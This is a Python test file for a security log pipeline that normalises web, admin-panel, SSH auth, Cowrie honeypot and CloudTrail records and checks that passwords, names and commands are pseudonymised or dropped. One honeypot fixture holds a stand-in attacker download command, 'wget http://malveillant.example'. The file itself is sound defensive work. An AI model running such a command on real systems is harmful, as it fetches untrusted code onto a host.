import gzip
import json

import pytest
from pydantic import ValidationError

from devsec import sources
from devsec.replay import EXTRACTS
from devsec.schemas import event_adapter
from test_pipeline import config, sample

KEY = {"pseudonym_key": "cd" * 32}


def valid(event):
    return event_adapter.validate_python(event)


def test_replay_contract_is_separate_from_the_lab():
    event = sources.web_line('192.0.2.4 - - [29/Apr/2025:12:00:00 +0700] "GET /page?jeton=abc HTTP/1.1" 404 12 "-" "curl"', "serveur", "f:1")
    assert valid(event).environment == "replay"
    # A lab event cannot declare itself real, nor a real one use the services or fields of the lab.
    for wrong in (dict(event, synthetic=True), dict(event, environment="lab"), dict(event, service="demo-app"),
                  dict(event, source="sshd"), dict(event, password="x"), dict(event, path="/page?jeton=abc"),
                  dict(sample(), synthetic=False)):
        with pytest.raises(ValidationError):
            valid(wrong)


@pytest.mark.parametrize("line,method,path,status", [
    ('192.0.2.4 - - [29/Apr/2025:12:00:00 +0700] "GET /a/b?mot-de-passe=x HTTP/1.1" 200 5 "-" "-"', "GET", "/a/b", 200),
    ('192.0.2.4 - - [29/Apr/2025:12:00:00 +0700] "GET http://exemple.org/a#b HTTP/1.1" 301 5', "GET", "/a", 301),
    (r'192.0.2.4 - - [29/Apr/2025:12:00:00 +0700] "\x16\x03\x01" 400 5', "-", "/", 400),
    ('"site.example 192.0.2.4 - - [29/Apr/2025:12:00:00 +0700] "GET /été HTTP/1.1" 200 5', "GET", "/%C3%A9t%C3%A9", 200)])
def test_web_line(line, method, path, status):
    event = valid(sources.web_line(line, "serveur", "f:1"))
    assert (event.method, event.path, event.status_code) == (method, path, status)
    assert event.event_time.isoformat() == "2025-04-29T05:00:00+00:00"


def test_unreadable_web_line_is_left_out():
    assert sources.web_line("ligne tronquée", "serveur", "f:1") is None


def test_panel_line_adds_login_and_operation():
    line = '192.0.2.4 - - [29/Apr/2025:06:00:00 +0000] "POST {} HTTP/1.1" {} {}'
    kinds = lambda path, status, size: [(e["event_type"], e.get("operation")) for e in map(
        lambda e: valid(e).model_dump(), sources.panel_line(line.format(path, status, size), "serveur", "p:1"))]
    assert kinds("/verifyLogin", 200, 56) == [("http.access", None), ("auth.success", None)]
    assert kinds("/verifyLogin", 200, 66) == [("http.access", None), ("auth.failure", None)]
    assert kinds("/verifyLogin", 200, 1234) == [("http.access", None)]  # Unknown size: no guess.
    assert kinds("/users/submitUserCreation", 200, 9) == [("http.access", None), ("audit.rights_change", "account.create")]
    assert kinds("/websites/submitWebsiteDeletion", 200, 9) == [("http.access", None), ("audit.privileged_operation", "site.delete")]
    assert kinds("/users/submitUserCreation", 403, 9) == [("http.access", None)]


def test_auth_log_accounts_repeats_and_deduced_address():
    lines = ["Apr 29 06:00:00 h sshd[7]: Failed password for invalid user marie from 192.0.2.9 port 1 ssh2\n",
             "Apr 29 06:00:01 h sshd[7]: message repeated 2 times: [ Failed password for root from 192.0.2.9 port 1 ssh2]\n",
             "Apr 29 06:00:02 h sudo: marie : TTY=pts/0 ; COMMAND=/bin/echo secret\n",
             "Apr 29 06:01:00 h sshd[8]: Accepted password for root from 192.0.2.5 port 2 ssh2\n",
             "Apr 29 06:02:00 h useradd[9]: new user: name=invite, UID=1001\n",
             "Apr 29 06:03:00 h sshd[8]: pam_unix(sshd:session): session closed for user root\n",
             "Apr 29 06:04:00 h userdel[9]: delete user 'invite'\n"]
    events = [valid(e).model_dump(mode="json") for e in sources.auth_log(lines, "serveur", 2025, KEY, "auth.log")]
    assert [e["event_type"] for e in events] == ["auth.failure"] * 3 + ["auth.success"] + ["audit.rights_change"] * 2
    assert len({e["event_id"] for e in events}) == 6
    assert [e["privileged"] for e in events[:4]] == [False, True, True, True]
    assert (events[4]["source_ip"], events[4]["link"]) == ("192.0.2.5", "session")
    assert (events[5]["source_ip"], events[5]["link"]) == (None, None)  # The root session was closed.
    text = json.dumps(events)
    assert not any(word in text for word in ("marie", "invite", "secret"))


def test_cowrie_links_commands_without_storing_them():
    record = lambda kind, second, **more: json.dumps({"eventid": "cowrie." + kind, "ts": f"2025-06-27T12:00:0{second}+00:00", "session": "s1",
                                                      "sensor": "capteur-a", "username": None, **more}).encode()
    lines = [record("command.input", 3, input="wget http://malveillant.example"), record("login.success", 2, username="root", password="admin123"),
             record("login.failed", 1, username="root", password="1234"), record("session.connect", 0, src_ip="c65ee78b"),
             record("client.version", 0)]
    events = [valid(e).model_dump(mode="json") for e in sources.cowrie_day(lines, KEY)]
    assert [e["event_type"] for e in events] == ["auth.failure", "auth.success", "session.command"]
    assert events[1]["session_id"] == events[2]["session_id"] and events[0]["session_id"] is None
    assert len({e["source_ip"] for e in events}) == 1 and events[0]["source_ip"].startswith("fd")
    text = json.dumps(events)
    assert not any(word in text for word in ("admin123", "1234\"", "wget", "malveillant", "capteur-a", "c65ee78b"))


def test_cloudtrail_results_and_sensitive_reads():
    record = lambda name, **more: {"eventID": name, "eventTime": "2020-10-07T08:08:20Z", "eventName": name, "eventSource": "ec2.amazonaws.com",
                                   "sourceIPAddress": "192.0.2.7", "userIdentity": {"arn": "arn:aws:iam::811596193553:user/marie"}, **more}
    read = lambda *a, **k: valid(sources.cloudtrail_record(record(*a, **k), KEY))
    assert (read("DescribeVpcs").result, read("DescribeVpcs").sensitive) == ("allowed", False)
    assert read("DescribeVpcs", errorCode="Client.UnauthorizedOperation").result == "denied"
    assert read("DescribeVpcs", errorCode="Client.InvalidParameterValue").result == "error"
    assert read("GetSecretValue").sensitive
    assert read("DescribeInstanceAttribute", requestParameters={"attribute": "userData"}).sensitive
    assert not read("DescribeInstanceAttribute", requestParameters={"attribute": "groupSet"}).sensitive
    assert "marie" not in read("DescribeVpcs").model_dump_json()
    assert sources.cloudtrail_record(record("DescribeVpcs", sourceIPAddress="ec2.amazonaws.com"), KEY) is None


def test_library_addresses_are_stable_and_depend_on_the_key():
    record = {"timestamp": "2018-03-27T18:34:00.000Z", "ip": "66.249.34457", "method": "GET", "resource": "/Search?lookfor=nom", "response": "200"}
    event = valid(sources.library_record("r1", record, KEY))
    assert event.path == "/Search" and event.source_ip == sources.masked_address(KEY, "66.249.34457")
    assert event.source_ip != sources.masked_address({"pseudonym_key": "ab" * 32}, "66.249.34457")
    assert sources.library_record("r2", {**record, "response": "-"}, KEY) is None


@pytest.mark.parametrize("name,count", [("bibliotheque", 2125), ("serveur", 2270), ("pots-de-miel", 969)])
def test_delivered_extracts_follow_the_contract(name, count):
    lines = gzip.decompress((EXTRACTS / f"{name}.jsonl.gz").read_bytes()).splitlines()
    events = [event_adapter.validate_json(line) for line in lines]
    assert len(events) == len({e.event_id for e in events}) == count
    assert not any(e.synthetic for e in events)
    assert [e.event_time for e in events] == sorted(e.event_time for e in events)
